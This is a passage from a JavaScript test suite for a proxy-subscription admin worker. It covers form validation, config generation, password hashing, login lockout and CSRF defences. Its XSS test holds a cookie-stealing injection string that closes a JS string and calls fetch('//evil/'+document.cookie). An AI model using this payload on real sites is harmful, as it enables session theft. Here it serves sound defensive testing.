    ok(/^anytls:\/\/p%3Aw%231@1\.2\.3\.4:28443\?sni=a\.example\.com#AT-1$/.test(T.shareLink({ name: 'AT-1', own: true, o: AOWN.at1 })), 'anytls 自有节点分享链接')
  }
  ok(S('随便一段文字') === null && S('') === null, '非链接返回 null')

  const ui = T.adminHTML(true, true)
  ok(/从分享链接导入/.test(ui), '添加弹窗里有导入入口')
  ok(/id="oimpb"/.test(ui), '有解析按钮')
  ok(/api\('\/api\/parse-share'/.test(ui), '调用解析接口')
  ok(/opt\.click\(\)/.test(ui), '协议下拉是自定义组件，靠点击触发重绘')
  ok(!/从分享链接导入[\s\S]{0,200}isNew \? '' :/.test(ui) && /isNew \?[\s\S]{0,80}从分享链接导入/.test(ui),
     '只在新建时显示导入框（编辑已有节点时标识不可改）')
}

sec('46. 全部表单：错误显示在字段下方，不清空重填')
{
  const ui = T.adminHTML(true, true)
  const src = fs.readFileSync(require('path').join(__dirname, '..', 'worker.js'), 'utf8')

  // 每个带输入的表单都要走 onSubmit，否则就还是「关窗口 + 角落 toast」的老路
  const forms = ['editOwn', 'editPol', 'editLib', 'editSettings', 'editDns', 'editChain', 'changePwd', 'addUp', 'editUp', 'editProf']
  const missing = []
  for (const f of forms) {
    const i = ui.indexOf('window.' + f + ' = async')
    if (i < 0) { missing.push(f + '(找不到)'); continue }
    const nxt = ui.indexOf('\nwindow.', i + 10)
    const body = ui.slice(i, nxt < 0 ? undefined : nxt)
    if (!/onSubmit/.test(body)) missing.push(f)
  }
  ok(missing.length === 0, '所有表单都用 onSubmit 校验' + (missing.length ? '：' + missing.join(', ') : `（共 ${forms.length} 个）`))

  // 提交期的校验一律不能再用 toast —— 那意味着弹窗已经关了
  const stillToast = []
  for (const f of forms) {
    const i = ui.indexOf('window.' + f + ' = async')
    const nxt = ui.indexOf('\nwindow.', i + 10)
    const body = ui.slice(i, nxt < 0 ? undefined : nxt)
    const after = body.indexOf('onSubmit')
    // onSubmit 之前的 toast 是打开弹窗前的前置检查（数据没加载/没有可选项），那是合理的
    if (/return toast\(/.test(body.slice(after))) stillToast.push(f)
  }
  ok(stillToast.length === 0, '提交校验不再用 toast' + (stillToast.length ? '：' + stillToast.join(', ') : ''))

  // 每个表单至少有一处把错误定位到具体字段
  const noField = forms.filter(f => {
    const i = ui.indexOf('window.' + f + ' = async')
    const nxt = ui.indexOf('\nwindow.', i + 10)
    return !/field:/.test(ui.slice(i, nxt < 0 ? undefined : nxt))
  })
  ok(noField.length === 0, '每个表单都能定位到出错字段' + (noField.length ? '：' + noField.join(', ') : ''))

  // 订阅源拉不通时不再叠第二个弹窗 —— 那个表单本来就有粘贴框
  ok(!/const pasteBox/.test(ui), '移除了二级粘贴弹窗')
  ok(/b\.__retry = 1/.test(ui), '首次拉不通留在原弹窗提示，再点一次才强制添加')
  ok(/粘到下面的框里再保存/.test(ui), '就地告诉用户下一步怎么做')

  // 策略：什么都不匹配的策略只会生成一个用不上的空分组
  ok(/至少要有一条匹配规则/.test(ui), '策略要求至少一条匹配规则')
  ok(/已有同名策略/.test(ui), '策略重名会被拦下')
  // 域名集：空的不会产生任何规则
  ok(/空域名集不会产生任何规则/.test(ui), '域名集要求至少一个域名')
  // 站点设置：IP 格式当场校验，不必等服务端。用的是注入进页面的服务端同一个函数
  ok(/lines2\('#stip'\)\.find\(cidrErr\)/.test(ui), '直连 IP 前端就校验格式')
  // DNS：三组各自的约束
  ok(/引导 DNS 必须是纯 IP，「/.test(ui), '引导 DNS 校验并指出是哪一条不合格')
  ok(/不是有效地址 —— 要 https:\/\/ 开头的 DoH/.test(ui), '其它组校验地址格式')

  ok(/box\.querySelectorAll\('\.ferr'\)\.forEach/.test(ui), '每次提交先清掉上一轮的错误')
}

sec('47. 前端正则不能被模板字符串吃掉反斜杠')
{
  // adminHTML 整个是一个模板字符串，里面写 /[^\w-]/ 会被 JS 解析成 /[^w-]/ ——
  // 反斜杠被当成未知转义丢掉，正则语义完全变了却照样能编译，静态检查看不出来。
  // 实测踩过：标识清洗正则退化成 [^w-]，填 "probe1" 会被清空后报「没有可用字符」；
  // 端口校验退化成 /^d+$/，443 直接判为非法。必须实际把正则跑一遍。
  const ui = T.adminHTML(true, true)

  const grab = (re, label) => {
    const m = ui.match(re)
    ok(!!m, '找得到' + label + '的正则')
    return m ? new RegExp(m[1].slice(1, m[1].lastIndexOf('/')), m[1].slice(m[1].lastIndexOf('/') + 1)) : null
  }


  const portRe = grab(/if \(!(\/\^[^)]+?\/)\.test\(val\('op'\)\)/, '端口校验')
  if (portRe) {
    ok(portRe.test('443') && portRe.test('8443'), '数字端口通过')
    ok(!portRe.test('abc') && !portRe.test('44a') && !portRe.test(''), '非数字被拒')
  }

  // 直连 IP 的校验是把服务端函数原样注入页面的：从页面里抠出那一段实跑，判定必须和服务端一致
  const ipAt = ui.indexOf('const CIDR_MIN = '), ipEnd = ui.indexOf('window.editSettings', ipAt)
  ok(ipAt > 0 && ipEnd > ipAt, '找得到注入页面的直连 IP 校验')
  if (ipAt > 0 && ipEnd > ipAt) {
    const feErr = new Function(ui.slice(ipAt, ipEnd) + '\nreturn cidrErr')()
    const cases = ['203.0.113.10', '1.2.3.4', '198.51.100.0/24', '10.0.0.0/8', '203.0.113.10/32', '10.64.1.0/10', '10.0.0.0/7', '203.0.113.256', '10.0.0.010', '10.0.0.0/33', '1.2.3', 'abc']
    const diff = cases.filter(x => feErr(x) !== T.cidrErr(x))
    ok(diff.length === 0, '页面里的校验与服务端判定逐条一致' + (diff.length ? '：' + diff.join(', ') : ''))
    ok(!feErr('203.0.113.10') && !feErr('198.51.100.0/24') && !!feErr('abc') && !!feErr('1.2.3'), '地址和网段通过，非 IP 被拒')
  }

  // 兜底：扫描已知的「被吃掉」残骸形态
  const wrecks = [[/\[\^w-\]/, '[^w-]'], [/\^d\+\$/, '^d+$'], [/\(\?:d\{/, '(?:d{']]
  const hit = wrecks.filter(([re]) => re.test(ui)).map(([, n]) => n)
  ok(hit.length === 0, '前端 JS 里没有反斜杠被吞的正则残骸' + (hit.length ? '：' + hit.join(', ') : ''))

  // 所有前端正则都必须能编译
  const bad = []
  for (const m of ui.matchAll(/\/(?:\\.|\[[^\]]*\]|[^/\n\\])+\/[gimsuy]*/g)) {
    const lit = m[0]
    if (!/\\[wdsWDSbB]|\{\d/.test(lit)) continue
    try { new RegExp(lit.slice(1, lit.lastIndexOf('/')), lit.slice(lit.lastIndexOf('/') + 1)) }
    catch (e) { bad.push(lit.slice(0, 40)) }
  }
  ok(bad.length === 0, '前端正则均可编译' + (bad.length ? '：' + bad[0] : ''))
}

sec('48. 节点标识自动生成，不再暴露给用户')
{
  // 标识是内部引用（策略里的 own:xxx）。用户在策略下拉里看到的一直是节点名，
  // 从头到尾接触不到它，却曾经要人手填、还得遵守「只能字母数字连字符」。
  const ui = T.adminHTML(true, true)
  ok(!/id="ok"/.test(ui), '新建表单里没有标识输入框')
  ok(/自动生成，不可改/.test(ui), '编辑时以只读形式展示，便于排查')
  ok(/let k = key\s*\n\s*if \(!k\) \{/.test(ui), '新建才生成，已有节点沿用原标识')
  ok(/for \(let n2 = 2; ow\[k\]; n2\+\+\)/.test(ui), '重名时加序号，不覆盖已有节点')
  ok(!/补个标识/.test(ui), '文案里不再提「补个标识」')

  // 把生成逻辑抠出来实际跑一遍，确认产出合法且稳定
  const gen = (name, ow) => {
    const base = 'n' + Math.abs([...name].reduce((x, c) => x * 31 + c.charCodeAt(0) | 0, 7)).toString(36)
    let k = base
    for (let n2 = 2; ow[k]; n2++) k = base + '-' + n2
    return k
  }
  const k1 = gen('美西-AI-Vision', {})
  ok(/^[\w-]+$/.test(k1), `生成的标识只含合法字符（${k1}）`)
  ok(gen('美西-AI-Vision', {}) === k1, '同名生成同一个标识，稳定')
  ok(gen('香港中转', {}) !== k1, '不同名生成不同标识')
  const k2 = gen('美西-AI-Vision', { [k1]: {} })
  ok(k2 === k1 + '-2', `重名自动加序号（${k2}）`)
  const k3 = gen('美西-AI-Vision', { [k1]: {}, [k1 + '-2']: {} })
  ok(k3 === k1 + '-3', '连续重名继续递增')
  // 中文名也要能生成合法标识 —— 这正是以前手填时最容易翻车的输入
  ok(/^[\w-]+$/.test(gen('测试节点', {})), '纯中文名也生成合法标识')
  ok(/^[\w-]+$/.test(gen('🇺🇸 美国 01', {})), '带 emoji 的名字同样')

  // 策略指向的是 own:标识，标识变了策略就断了 —— 所以编辑时绝不能重新生成
  const src = fs.readFileSync(require('path').join(__dirname, '..', 'worker.js'), 'utf8')
  ok(/已有节点的标识保持不变，否则策略会失效/.test(src), '代码里写明了为什么编辑时不能改')
}

sec('49. 自有节点的服务器地址不得被改写')
{
  // 曾经有过一版 ownHost()：节点地址只要不是 IP，就用 settings.directIPs[0] 顶掉，
  // 前提是「自有节点都在同一台机」。一旦加了第二台，新节点就拿着自己的密钥去连
  // 第一台的 IP，表现为握手失败、一直 timeout —— 而配置页上地址显示得好好的。
  const own = {
    a: { name: '美西', type: 'vless', s: 'cloud.example.com', p: 443, u: '11111111-2222-3333-4444-555555555555', sni: 'www.bing.com', pk: 'PK', sid: '01', net: 'tcp', flow: 'xtls-rprx-vision' },
    b: { name: '香港', type: 'hysteria2', s: 'hk2.example.com', p: 8443, u: 'pwd', sni: 'hk2.example.com', obfs: 'salamander', opwd: 'o' },
    c: { name: '直填IP', type: 'hysteria2', s: '203.0.113.9', p: 8443, u: 'pwd', sni: 's', obfs: 'salamander', opwd: 'o' },
  }
  const st = { ...T.DEFAULT_SETTINGS, domain: 'sub.example.com', directIPs: ['198.51.100.137'], directDomains: [] }
  const cy = T.genClash(false, [], P, LIB, own, st)
  const d = yaml ? yaml.load(cy) : null
  if (d) {
    const byName = {}
    d.proxies.forEach(p => { byName[p.name] = p })
    ok(byName['美西'].server === 'cloud.example.com', '第一台的地址原样下发')
    ok(byName['香港'].server === 'hk2.example.com', '第二台指向自己的域名，不被第一个直连 IP 顶掉')
    ok(byName['直填IP'].server === '203.0.113.9', '直接填 IP 的照常')
    ok(!d.proxies.some(p => p.server === '198.51.100.137'), '没有任何节点被替换成 directIPs[0]')

    // 对症的做法：把节点域名排除出 fake-ip，而不是拿一个 IP 覆盖所有节点
    const f = d.dns['fake-ip-filter'] || []
    ok(f.includes('cloud.example.com') && f.includes('hk2.example.com'), '节点域名都进了 fake-ip-filter')
    ok(!f.includes('203.0.113.9'), '纯 IP 不必加进过滤表')
  }
  // sing-box 一直是直接用 n.s，一并守住
  const sb = JSON.parse(T.genSB([], P, LIB, own, st))
  const hk = sb.outbounds.find(o => o.tag === '香港')
  ok(hk && hk.server === 'hk2.example.com', 'sing-box 侧同样不改写')

  const src = fs.readFileSync(require('path').join(__dirname, '..', 'worker.js'), 'utf8')
  ok(!/function ownHost/.test(src), 'ownHost 已移除')
  ok(!/directIPs\)\s*\|\|\s*\[\]\)\[0\]/.test(src), '不再有「取第一个直连 IP 当节点地址」的逻辑')
}

sec('50. Shadowrocket 原生 conf')
{
  const sr = T.genSR(false, up, P, LIB, OWN, SET)
  ok(/\[General\]/.test(sr) && /\[Proxy\]/.test(sr) && /\[Proxy Group\]/.test(sr) && /\[Rule\]/.test(sr), '含 [General]/[Proxy]/[Proxy Group]/[Rule]')

  const vlessLine = sr.split('\n').find(l => l.startsWith(OWN.usV2.name + ' ='))
  const hy2Line = sr.split('\n').find(l => l.startsWith(OWN.usH.name + ' ='))
  ok(vlessLine && /\bvless\b/.test(vlessLine) && /public-key=/.test(vlessLine) && vlessLine.includes(OWN.usV2.u), '自有 VLESS 含 vless、public-key 与 uuid')
  ok(hy2Line && /\bhysteria2\b/.test(hy2Line) && /auth=/.test(hy2Line), '自有 HY2 含 hysteria2 与 auth=')

  const ridx = d => {
    const lines = sr.split('\n')
    return lines.findIndex(l => l.startsWith('DOMAIN-SUFFIX,' + d + ','))
  }
  ok(ridx('youtube.com') >= 0 && ridx('googleapis.com') >= 0 && ridx('youtube.com') < ridx('googleapis.com'), 'YouTube DOMAIN-SUFFIX 先于 googleapis')
  ok(ridx('youtubei.googleapis.com') < ridx('googleapis.com'), 'youtubei 先于 googleapis')
  ok(!/PROCESS-NAME/.test(sr), 'SR 不含 PROCESS-NAME')

  const yt = sr.split('\n').find(l => l.startsWith('📺 YouTube ='))
  ok(yt && /🇯🇵 日本/.test(yt) && /🚀 节点选择/.test(yt) && /DIRECT/.test(yt), 'YouTube 组含日本组与回退')
  ok(yt && !/🇯🇵 日本 \d/.test(yt), 'YouTube 组不罗列每个机场节点')
  const ytMembers = yt ? yt.split(',').map(s => s.trim()) : []
  ok(ytMembers.length <= 6, `YouTube 组很小（${ytMembers.length} 段）`)

  ok(!/fake-ip/i.test(sr) && !/GEOSITE/i.test(sr), '不含 Clash fake-ip / GEOSITE')
  ok(/FINAL,🚀 节点选择/.test(sr), '白名单兜底走节点选择')
  ok(/FINAL,DIRECT/.test(T.genSR(true, up, P, LIB, OWN, SET)), '黑名单兜底走 DIRECT')
  ok(/bypass-system = true/.test(sr) && /dns-server = /.test(sr), '[General] 含 bypass-system 与 dns-server')
  ok(/ipv6 = false/.test(sr), 'iOS 关闭 IPv6，避免 TUN 双栈导致整机没网')
  ok(!/dns-server = [^\n]*https:\/\//.test(sr), 'dns-server 不含 DoH URL')

  ok(T.detectFmt('Clash Verge/v2.4.0', '') === 'clash', 'Clash Verge UA → clash')
  ok(T.detectFmt('clash-verge/v2.0.0', '') === 'clash', 'clash-verge UA → clash')
  ok(T.detectFmt('Shadowrocket/2.2.65 CFNetwork', '') === 'shadowrocket', 'Shadowrocket UA → shadowrocket')
  ok(T.detectFmt('Mozilla/5.0', 'sr') === 'shadowrocket', 'fmt=sr → shadowrocket')
  ok(T.detectFmt('Clash Verge', 'shadowrocket') === 'shadowrocket', 'fmt=shadowrocket 优先于 UA')
  ok(T.detectFmt('sing-box', '') === 'singbox', 'sing-box UA → singbox')
  ok(T.detectFmt('Clash Verge', 'singbox') === 'singbox', 'fmt=singbox → singbox')
  ok(T.detectFmt('Shadowrocket/2.2', 'clash') === 'clash', '显式 fmt=clash 压过 Shadowrocket UA')
  ok(T.detectFmt('v2rayN/6.45', '') === 'clash', 'v2rayN UA → clash')
  ok(T.detectFmt('', 'v2rayn') === 'clash', 'fmt=v2rayn → clash')
  ok(T.detectFmt('', 'share') === 'share', 'fmt=share → share')
  ok(T.detectFmt('CFNetwork/1496.0.7 Darwin/23.5.0', '') === 'shadowrocket', 'Mac 更新常用 CFNetwork UA → shadowrocket')
  ok(T.detectFmt('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15', '') === 'clash', 'Safari 仍走 Clash')
  ok(T.detectFmt('', '', 'shadowrocket') === 'shadowrocket', 'flag=shadowrocket → conf')
  ok(T.detectFmt('CFNetwork/1 Darwin/1', 'clash', 'shadowrocket') === 'clash', '显式 fmt=clash 压过 flag')

  const src = fs.readFileSync(require('path').join(__dirname, '..', 'worker.js'), 'utf8')
  ok(/detectFmt\(ua, url\.searchParams\.get\('fmt'\), url\.searchParams\.get\('flag'\)\)/.test(src), 'handle 走 detectFmt')
  ok(!/fmt === 'sr' \|\| fmt === 'shadowrocket' \|\| fmt === 'v2rayn'\) fmt = 'clash'/.test(src), '不再把 SR 并进 clash')

  const ui = T.adminHTML(true, true)
  ok(/fmt=shadowrocket/.test(ui), '管理端提示 &fmt=shadowrocket')
  ok(/Shadowrocket 同一地址按 UA 下发原生 conf/.test(ui), '提示 SR 是原生 conf')
  ok(!/Shadowrocket · v2rayN 直接用地址即可/.test(ui), '不再把 Shadowrocket 和 Clash YAML 捆在一起')

  const cdConf = T.contentDisposition('主订阅', 'conf')
  ok(/filename="subscription\.conf"/.test(cdConf), 'SR ASCII 文件名补 .conf')
  const star = decodeURIComponent((cdConf.match(/filename\*=UTF-8''(.+)$/) || [])[1] || '')
  ok(star === '主订阅.conf', 'filename* 为档案名 + .conf')

  // 未知协议跳过，不写半成品行
  const weird = [{ name: '👻 未知', region: 'jp', kv: { type: 'wireguard', server: 'x.example.invalid', port: '443' } }]
  const srSkip = T.genSR(false, weird, [], LIB, {}, SET)
  ok(!/wireguard/.test(srSkip) && !/👻 未知 = /.test(srSkip), '未知协议整节点跳过')
}

// 管理端脚本按函数切块：弹窗表单的模板和读取逻辑都在同一个 window.xxx 里
const uiBlocks = () => {
  const ui = T.adminHTML(true, true)
  const js = ui.slice(ui.indexOf('<script>'), ui.lastIndexOf('</script>'))
  const marks = [...js.matchAll(/\n(?:window\.(\w+) = async|async function (\w+)|function (\w+))/g)]
    .map(m => ({ i: m.index, name: m[1] || m[2] || m[3] }))
  return marks.map((m, k) => ({ name: m.name, body: js.slice(m.i, k + 1 < marks.length ? marks[k + 1].i : undefined) }))
    .filter(b => /modal\(\{/.test(b.body))
}

sec('51. 表单读取的元素必须在模板里存在')
{
  // 站点设置的输入框叫 stdm，保存时却去读 #std —— querySelector 拿到 null，
  // 点保存就是「Cannot read properties of null (reading 'value')」，
  // 直连域名、直连 IP、强制代理域名一样都存不进去。正则扫不出这种错，只能逐个表单对账。
  const ui = T.adminHTML(true, true)
  const dynamic = T.DNS_GROUPS.map(g => 'dg_' + g.k)     // editDns 按分组拼出来的 id
  const bad = [], checked = []
  for (const { name, body } of uiBlocks()) {
    const defined = new Set(dynamic)
    for (const x of body.matchAll(/id="([\w-]+)"/g)) defined.add(x[1])
    for (const x of body.matchAll(/(?:selectHTML|chipsHTML|ta)\('([\w-]+)'/g)) defined.add(x[1])
    const used = new Set()
    for (const x of body.matchAll(/querySelector(?:All)?\('#([\w-]+)/g)) used.add(x[1])
    for (const x of body.matchAll(/\b(?:val|put)\('([\w-]+)'/g)) used.add(x[1])
    // field 指向出错时要高亮的输入框，写错了错误提示就找不到落脚处
    for (const x of body.matchAll(/field:([^}\n]*)/g))
      for (const y of x[1].matchAll(/'([\w-]+)'(?!\s*\+)/g)) used.add(y[1])
    if (used.size) checked.push(name)
    for (const u of used) if (!defined.has(u)) bad.push(`${name} → #${u}`)
  }
  ok(checked.length >= 10, `逐个表单核对了元素 id（${checked.length} 个表单）`)
  ok(bad.length === 0, '读取的 id 都在模板里' + (bad.length ? '：' + bad.join('，') : ''))
  ok(/domain: b\.querySelector\('#stdm'\)/.test(ui), '站点设置读的是 #stdm')
  // 没加载到就打开的话，拿空表单一保存，白名单、黑名单会被整份清空
  ok(/站点设置还没加载出来/.test(ui), '站点设置没加载到时不打开')
}

sec('52. 弹窗不会被误触关掉')
{
  // 以前点遮罩就关。更要命的是在输入框里拖选文字、拖 textarea 的缩放手柄时，
  // 只要在弹窗外松手，click 就派给按下点和松开点的公共祖先 —— 遮罩本身，
  // 弹窗应声而关、填的全丢。中文输入法按 Esc 撤候选词，也会把弹窗一起关掉。
  const ui = T.adminHTML(true, true)
  const m = ui.slice(ui.indexOf('function modal('), ui.indexOf('function bindSwitch'))
  ok(m.length > 500, '找到 modal 实现')
  ok(!/e\.target === bd\) close\(/.test(m) && !/bd\.onclick/.test(m), '点遮罩不再关窗')
  ok(/pointerdown/.test(m) && /downOnBd/.test(m), '按下也在遮罩上才算点遮罩，拖选出界不算')
  ok(/data-close/.test(m) && /icon\('x'\)/.test(m) && /<g id="i-x"/.test(ui), '右上角有关闭按钮')
  ok(/\.md \.x\{position:absolute/.test(ui), '关闭按钮定位在右上角')
  ok(/xBtn\.onclick = \(\) => close\(null\)/.test(m), '关闭按钮直接关，不做拦截')
  ok(/e\.isComposing/.test(m) && /keyCode === 229/.test(m) && /compositionend/.test(m), 'Esc / Enter 放过输入法组字')
  ok(/const pristine = state\(\)/.test(m) && /if \(dirty\(\)\)/.test(m), '改过的表单 Esc 不一键关掉')
  ok(/\.sel\.open'\)\) return closeAllSel\(\)/.test(m), '下拉展开时 Esc 只收起下拉')
  ok(/\.pop\(\) !== bd\) return/.test(m), '叠了两层时只有最上层响应 Esc')
  // noCancel 的弹窗没有取消按钮，绑定前不判空就抛异常，「知道了」跟着失灵
  ok(/const cancelBtn = bd\.querySelector\('\[data-x\]'\)\s*if \(cancelBtn\)/.test(m), '没有取消按钮的弹窗不再抛异常')
  ok(!/bd\.querySelector\('\[data-x\]'\)\.onclick/.test(m), '不再对可能为空的取消按钮直接赋值')
  ok(/const fit = ta =>/.test(m), '名单输入框随内容撑高，不必去拖缩放手柄')
}

sec('53. 表单里的开关都能点')
{
  // DNS 设置里「境外 DNS 走代理」「fake-ip」「IPv6」三个开关以前谁都没绑点击，点了纹丝不动
  const ui = T.adminHTML(true, true)
  ok(/function bindSwitch\(root\)/.test(ui), '有统一的开关绑定')
  const unbound = []
  for (const { name, body } of uiBlocks()) {
    // 表单开关：带 id、没有自己的 onclick（列表行上的开关各自 onclick 直接存盘）
    const sws = [...body.matchAll(/<button class="sw" id="([\w-]+)"(?![^>]*onclick)/g)].map(x => x[1])
    if (sws.length && !/bindSwitch\(b\)/.test(body)) unbound.push(name + ': ' + sws.join(','))
  }
  ok(unbound.length === 0, '每个带开关的表单都绑了点击' + (unbound.length ? '：' + unbound.join('；') : ''))
  ok(/window\.editDns = async[\s\S]*?bindSwitch\(b\)[\s\S]*?\nwindow\.addDnsPol/.test(ui), 'DNS 设置绑了开关')
}

sec('54. 订阅编辑：出错留在弹窗里')
{
  // 订阅编辑（含白名单 / 黑名单模式）是唯一还没改走 onSubmit 的表单：
  // 服务端一拒，弹窗已经关了，改的模式、勾的节点全丢
  const ui = T.adminHTML(true, true)
  const i = ui.indexOf('window.editProf = async')
  const body = ui.slice(i, ui.indexOf('\nwindow.', i + 10))
  ok(/onSubmit: async b =>/.test(body), '走 onSubmit')
  ok(/field:'sn'/.test(body) && /field:'stk'/.test(body), '名称与 token 就地校验并定位字段')
  ok(/PRF\.profiles\.slice\(\)/.test(body), '在副本上改，被拒时页面数据不跑偏')
  ok(!/saveProf\(/.test(body), '不再关窗后才保存')
  ok(/订阅列表还没加载出来/.test(body), '列表没加载到时不打开，免得残缺数组覆盖全部订阅')
}

// ===================== 本轮新增：安全、订阅页、规则测试、备份 =====================
const sess70 = async () => { const exp = String(Date.now() + 3600e3); return 'sess=' + encodeURIComponent(exp + '.' + await T.hmac(await T.sessionSecret(), exp)) }
const call70 = async (path, body, extra) => {
  const h = { Cookie: await sess70() }
  if (body !== undefined) h['Content-Type'] = 'application/json'
  Object.assign(h, extra || {})
  const req = new Request('https://x' + path, body !== undefined ? { method: 'POST', headers: h, body: JSON.stringify(body) } : { headers: h })
  const r = await T.apiRoute(req, new URL('https://x' + path), { waitUntil () {} })
  return { status: r.status, body: await r.clone().json().catch(() => null), headers: r.headers }
}
const keep70 = keys => { const o = {}; for (const k of keys) o[k] = KV[k]; return () => { for (const k of keys) { if (o[k] === undefined) delete KV[k]; else KV[k] = o[k] } } }

sec('70. 管理端 XSS：不可信内容不得进入内联事件的 JS 字符串')
{
  // 机场节点名、机场名都由第三方控制。只做 HTML 转义的值放进 onclick="f('…')"，
  // 浏览器解析属性时会把 &#39; 还原成单引号，恰好闭合 JS 字符串 —— 实测一次点击就能外带全部 token。
  const ui = T.adminHTML(true, true)
  const js = ui.slice(ui.indexOf('<script>'), ui.lastIndexOf('</script>'))
  const bad = [...js.matchAll(/on\w+="[^"]*'\$\{esc\(/g)].map(m => m[0].slice(0, 50))
  ok(bad.length === 0, '内联事件里没有「单引号 + esc()」的拼法' + (bad.length ? '：' + bad[0] : ''))
  ok(!/setAttribute\('onclick'/.test(js), '不再用 setAttribute 拼内联事件')
  ok(/const jsq = s => esc\(JSON\.stringify\(String\(s\)\)\)/.test(js), '有专门的 JS 字符串编码函数')
  ok(/onclick="toggle\(this\)"/.test(js), '节点开关只传 this，key 从 data-k 读')
  const sum = js.slice(js.indexOf('function sumOf'), js.indexOf('function ago'))
  ok(/esc\(\(opts\.find/.test(sum), 'sumOf 输出的名字经过转义')
  // jsq 的实际效果：闭合引号的企图被编码掉
  const esc = s => String(s).replace(/[&<>"']/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]))
  const jsq = s => esc(JSON.stringify(String(s)))
  const evil = `x');fetch('//evil/'+document.cookie);('`
  const attr = jsq(evil).replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&amp;/g, '&')
  ok(JSON.parse(attr) === evil, 'jsq 编码后属性值解码回来仍是同一个字符串字面量')
  // 每个内联事件调用的函数都得存在，拼错名字就是点了没反应
  const code = js.split('\n').filter(l => !/^\s*\/\//.test(l)).join('\n')   // 注释里的示例不算
  const called = new Set([...code.matchAll(/on(?:click|input|keydown)="(?:event\.stopPropagation\(\);)?\s*(?:if\([^)]*\))?\s*([A-Za-z_]\w*)\(/g)].map(m => m[1]))
  const skip = new Set(['this', 'event', 'if'])
  const missing = [...called].filter(f => !skip.has(f) && !new RegExp('(window\\.' + f + ' =|function ' + f + '\\()').test(js))
  ok(missing.length === 0, '内联事件调用的函数都已定义' + (missing.length ? '：' + missing.join(', ') : `（${called.size} 个）`))
}

sec('71. 密码：加盐 PBKDF2，老哈希登录时无感升级')
{
  const h1 = await T.hashPassword('correct horse'), h2 = await T.hashPassword('correct horse')
  ok(/^pbkdf2\$\d+\$[\w-]+\$[\w-]+$/.test(h1), '哈希串带算法、迭代次数、盐')
  ok(h1 !== h2, '同一密码两次哈希结果不同（有盐）')
  ok((await T.verifyPassword('correct horse', h1)).ok, '正确密码校验通过')
  ok(!(await T.verifyPassword('wrong horse', h1)).ok, '错误密码校验失败')
  const legacy = await T.sha256('oldpass123')
  const v = await T.verifyPassword('oldpass123', legacy)
  ok(v.ok && v.legacy, '老的无盐 sha256 仍能登录，并标记需要升级')
  ok(!(await T.verifyPassword('x', 'pbkdf2$999999999$aa$bb')).ok, '超出上限的迭代次数直接拒绝，不去算')
  ok(T.safeEq('abc', 'abc') && !T.safeEq('abc', 'abd') && !T.safeEq('abc', 'abcd'), 'safeEq 定长比较结果正确')

  const restore = keep70(['auth:password', 'auth:fail:198.51.100.7', 'auth:fail:unknown'])
  KV['auth:password'] = JSON.stringify(legacy)
  const login = async (pw, ip) => {
    const h = { 'Content-Type': 'application/json' }
    if (ip) h['CF-Connecting-IP'] = ip
    const req = new Request('https://x/admin/login', { method: 'POST', headers: h, body: JSON.stringify({ password: pw }) })
    const r = await T.adminRoute(req, new URL('https://x/admin/login'))
    return { status: r.status, body: await r.json(), cookie: r.headers.get('Set-Cookie') || '' }
  }
  let r = await login('oldpass123', '198.51.100.7')
  ok(r.status === 200 && /^sess=/.test(r.cookie), '老哈希能正常登录')
  ok(/^pbkdf2\$/.test(JSON.parse(KV['auth:password'])), '登录后已升级为 PBKDF2')
  ok(/HttpOnly/.test(r.cookie) && /SameSite=Lax/.test(r.cookie) && /Secure/.test(r.cookie), 'https 下 cookie 带 HttpOnly / Secure / SameSite')

  // 连续输错锁定
  for (let i = 0; i < 5; i++) r = await login('bad-' + i, '198.51.100.7')
  ok(r.status === 401 && /锁定/.test(r.body.msg), '第 5 次输错提示已锁定')
  r = await login('oldpass123', '198.51.100.7')
  ok(r.status === 429, '锁定期间密码对了也进不去')
  r = await login('oldpass123', '203.0.113.99')
  ok(r.status === 200, '别的 IP 不受影响')
  // 只认平台给的 IP：X-Forwarded-For 伪造不了新身份
  delete KV['auth:fail:unknown']
  for (let i = 0; i < 5; i++) {
    const req = new Request('https://x/admin/login', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Forwarded-For': '10.0.0.' + i }, body: JSON.stringify({ password: 'nope' }) })
    r = { status: (await T.adminRoute(req, new URL('https://x/admin/login'))).status }
  }
  const req6 = new Request('https://x/admin/login', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Forwarded-For': '10.0.0.99' }, body: JSON.stringify({ password: 'nope' }) })
  ok((await T.adminRoute(req6, new URL('https://x/admin/login'))).status === 429, '换 X-Forwarded-For 绕不过限速')
  restore()
}

sec('72. 会话、跨站与登出')
{
  // 畸形 cookie 以前会让 decodeURIComponent 抛异常，整个管理端 1101
  const bad = new Request('https://x/api/state', { headers: { Cookie: 'sess=%E0%A4%A.x' } })
  ok(await T.apiRoute(bad, new URL('https://x/api/state'), null).then(r => r.status) === 401, '畸形 cookie 当作未登录，不抛异常')
  let r = await call70('/api/sessions', {}, { Origin: 'https://evil.example' })
  ok(r.status === 403, '跨站 Origin 的写操作被拒')
  const noJson = new Request('https://x/api/sessions', { method: 'POST', headers: { Cookie: await sess70(), 'Content-Type': 'text/plain' }, body: '{}' })
  ok((await T.apiRoute(noJson, new URL('https://x/api/sessions'), null)).status === 403, '不是 JSON 的写请求被拒（跨站表单发不出 JSON）')
  const restore = keep70(['auth:secret'])
  const before = KV['auth:secret']
  r = await call70('/api/sessions', {})
  ok(r.status === 200 && KV['auth:secret'] !== before, '让其它设备下线 = 轮换签名密钥')
  ok(/^sess=/.test(r.headers.get('Set-Cookie') || ''), '当前设备换发新 cookie')
  restore()
  const getOut = await T.adminRoute(new Request('https://x/admin/logout'), new URL('https://x/admin/logout'))
  ok(getOut.status === 302 && !getOut.headers.get('Set-Cookie'), 'GET 登出不清 cookie（防 <img> 跨站踢人）')
  const formOut = await T.adminRoute(new Request('https://x/admin/logout', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' } }), new URL('https://x/admin/logout'))
  ok(formOut.status === 403, '跨站表单发来的登出被拒')
  const postOut = await T.adminRoute(new Request('https://x/admin/logout', { method: 'POST', headers: { 'Content-Type': 'application/json' } }), new URL('https://x/admin/logout'))
  ok(postOut.status === 204 && /Max-Age=0/.test(postOut.headers.get('Set-Cookie') || ''), '本站页面的 POST 登出清 cookie')
